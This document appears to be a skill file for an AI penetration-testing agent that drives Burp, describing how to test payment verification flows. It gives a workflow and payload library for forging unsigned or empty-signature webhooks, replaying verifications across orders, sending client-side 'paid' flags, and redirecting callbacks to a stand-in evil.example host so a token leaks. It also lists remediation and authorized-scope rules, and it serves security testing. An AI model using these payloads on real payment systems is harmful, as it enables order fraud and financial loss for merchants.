---
skill: payment-verification-bypass
name: Payment Verification Bypass Testing
version: 1.0.0
category: logic
severity: critical
owasp: [A04:2021]
cwe: [CWE-345, CWE-840]
tags: [vapt, logic, payment, verification, webhook]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, payment_provider, test_user]
outputs: [findings.json, poc/, evidence/]
---
# Payment Verification Bypass

## Purpose
Bypass payment verification — fake confirmation, manipulate callback,
forge webhook, skip signature check, replay valid verification.

> **Partial novelty over `99`** — `99` covers amount manipulation;
> this skill focuses on the **verification callback / webhook**
> specifically.

## Cross-refs
- **`99-business-logic-vulnerabilities`** — **primary** (Phase 1, 3)
- `144-payment-bypass` — skip payment entirely
- `151-transaction-replay` — replay a valid verification
- `90-http-request-smuggling` — smuggle forged callback

## When to Use
- Payment flow with callback / webhook from provider (Stripe, PayPal,
  Razorpay, etc.).
- Endpoint `/payment/verify`, `/payment/callback`, `/webhook/payment`.
- Client-supplied payment status.
- Payment signature validation in scope.

## Workflow
1. **Map the verification flow**:
   - Client → server: `POST /payment/create` → receive payment intent / ID.
   - Client → provider: redirect to provider checkout.
   - Provider → server: webhook `POST /webhook/payment` (signed).
   - Provider → client: redirect back `?status=success`.
   - Client → server: `POST /payment/verify`.
2. **Test client-supplied verification**:
   - `POST /payment/verify {"status": "success"}` — does server trust
     the client's word?
   - `POST /payment/verify {"paid": true}` — flag accepted?
3. **Test webhook without signature**:
   - Send `POST /webhook/payment {"event": "payment.success", "id": "<order>"}`.
   - If server accepts without signature check → forged payment.
4. **Test webhook with weak signature**:
   - Signature from another webhook (replay) → accepted?
   - Signature from another user's payment → accepted?
   - Empty signature → accepted?
   - Signature of `""` → accepted?
5. **Test callback URL tampering**:
   - `redirect_url=https://evil.example/success` → token leaked.
   - Open redirect (cross-ref `89`).
6. **Test verification replay** (cross-ref `151`):
   - Capture a valid verification for order A.
   - Replay to verify order B (without paying B).
7. **Test status tampering**:
   - `GET /payment/return?status=success&txn=<attacker-txn>` — accept?
   - `POST /payment/confirm {"verified": true}` — no verification.
8. **Test order ID substitution**:
   - Pay for cheap order A → get valid verification.
   - Submit verification with order B (expensive) → accepted?
9. **Test client-side flag tampering**:
   - `{"paid": true}` in profile update (cross-ref `59-mass-assignment`).
   - Cookie `payment_status=paid`.
10. **Confirm** — order marked paid without real charge.

## Payload Library

**Client-supplied status**
```json
{"status": "success"}
{"status": "completed"}
{"status": "paid"}
{"paid": true}
{"verified": true}
{"payment_status": "paid"}
{"transaction_status": "captured"}
```

**Webhook without signature**
```http
POST /webhook/payment HTTP/1.1
Content-Type: application/json

{"event": "payment.success", "order_id": "<order>", "amount": 100}
```

**Webhook empty signature**
```http
POST /webhook/payment HTTP/1.1
Stripe-Signature: 
Content-Type: application/json

{"event": "payment.success", "order_id": "<order>", "amount": 100}
```

**Webhook wrong signature**
```http
POST /webhook/payment HTTP/1.1
Stripe-Signature: t=1,v1=deadbeef
```
(If accepted → signature not validated.)

**Webhook replay**
```
1. Capture a valid webhook for order A.
2. Change `order_id` to order B.
3. Re-send.
4. If accepted → order B marked paid without payment.
```

**Callback tampering — status param**
```
GET /payment/return?status=success&txn=<attacker-txn>&order=<order>
```

**Callback tampering — order swap**
```
GET /payment/return?status=success&txn=<valid-txn>&order=<other-order>
```

**Callback tampering — open redirect**
```
GET /payment/return?status=success&redirect=https://evil.example
```

**Client-supplied payment intent ID**
```json
{"payment_intent_id": "pi_attacker_controlled"}
{"payment_reference": "fake-ref-12345"}
```

**Signature bypass attempts**
```
Stripe-Signature: (empty)
Stripe-Signature: invalid
Stripe-Signature: t=1,v1=  (base64 of anything)
Stripe-Signature: t=9999999999,v1=<valid-sig-replay>
Stripe-Signature: t=1,v1=<sig-for-different-body>
```

**Amount / currency mismatch**
```json
{"event": "payment.success", "order_id": "O", "amount": 1, "currency": "USD"}
```
(Pay $0.01, verify full order.)

**Signature header removal**
```
(Remove Stripe-Signature / X-Signature / HMAC headers entirely.)
```

**Case / encoding tricks**
```
{"status": "SUCCESS"}          (case)
{"status": "success "}         (trailing space)
{"status": "success\u0000"}    (null)
```

## Detection
| Signal | Meaning |
|---|---|
| Order fulfilled with amount 0 | Payment bypass confirmed |
| Webhook accepted without signature | Critical |
| Webhook signature not validated | Critical |
| Replay webhook → another order paid | Critical |
| Client `{"paid": true}` accepted | Critical |
| Order swap accepted | Critical |
| Callback URL redirect to evil | Token leak |

## False Positives
- Webhook signature required but test used wrong provider format.
- Server enforces idempotency on webhook ID.
- Payment amount verified against order amount.
- Order already paid → second verification rejected.
- WAF blocks forged webhook (retry with valid IP from provider).
- Test account has 0-price order (test env).

## Burp MCP Hooks
- `get_proxy_history` for payment flow capture.
- `send_http1_request` for forged webhooks / callbacks.
- `set_active_editor_contents` for Repeater (raw body for webhook).
- `send_burp_collaborator` for callback URL tampering OOB (redirect to
  collaborator).
- `get_burp_collaborator_interactions` to confirm.

## Reporting
Endpoint, technique (client-supplied status / forged webhook /
replay / signature bypass / order swap), payload, evidence (order
fulfilled without payment), impact (free orders, financial loss),
CVSS (critical).

## Remediation
- Verify webhook signature strictly (Stripe `stripe.webhooks.constructEvent`,
  PayPal `verifyIPN`).
- Reject webhooks without signature.
- Validate webhook event → server-side order lookup by event ID
  (not client-supplied order ID).
- Verify amount matches order amount.
- Idempotency on webhook ID (one event → one fulfillment).
- Reject client-supplied `paid` / `status` fields.
- Server-side payment state machine.
- Never trust `?status=success` from URL.
- Verify payment provider intent status server-side.
- Log all payment events.
- Reconcile orders vs payments periodically.
- Alert on signature failures.

## Safety & Rules
- Authorized scope only.
- **Use test payment methods only** — Stripe test mode, PayPal
  sandbox, or authorized production test account with minimal amount.
- **Do not** complete real payment for real orders without
  authorization.
- **Do not** trigger real refunds.
- **Do not** forge webhooks against production webhooks that affect
  other orders.
- Stop at proof.
- Revert any test orders (cancel, refund).
- Log every request.

## References
- OWASP: "Business Logic Vulnerabilities"
- CWE-345 / CWE-840
- Stripe: "Webhook signature verification"
- PortSwigger: "Business logic vulnerabilities"

## Card
```markdown
---
skill: payment-verification-bypass
card: true
full: full/145-payment-verification-bypass.md
severity: critical
---
# Payment Verification Bypass — Card

## Purpose
Fake payment confirmation / forge webhook / replay valid webhook.

## Load when
- Payment provider flow (Stripe, PayPal, Razorpay)
- `/payment/verify`, `/payment/callback`, `/webhook/payment`
- Client-supplied payment status

## Signals
- Webhook without signature required
- Client sends `{"paid": true}` / `{"status": "success"}`
- Callback `?status=success` in URL
- Order ID from callback param

## Top payloads
| Attack | Payload |
|---|---|
| Client status | `{"status":"success"}` |
| Webhook unsigned | `POST /webhook/payment {"event":"payment.success",...}` |
| Empty sig | `Stripe-Signature: ` |
| Replay webhook | copy valid, change `order_id` |
| Order swap | `?txn=valid&order=other` |
| Signature bypass | remove header / invalid signature |

## Confirmed when
- Order marked paid without real charge
- Webhook accepted without valid signature
- Replay webhook → other order paid

## MCP tools
`send_http1_request`, `set_active_editor_contents` (webhook bodies),
`send_burp_collaborator` (callback redirect OOB).

## Cross-refs
- **99 business logic** (primary)
- 144 payment bypass · 148 workflow
- 150 duplicate · 151 replay
```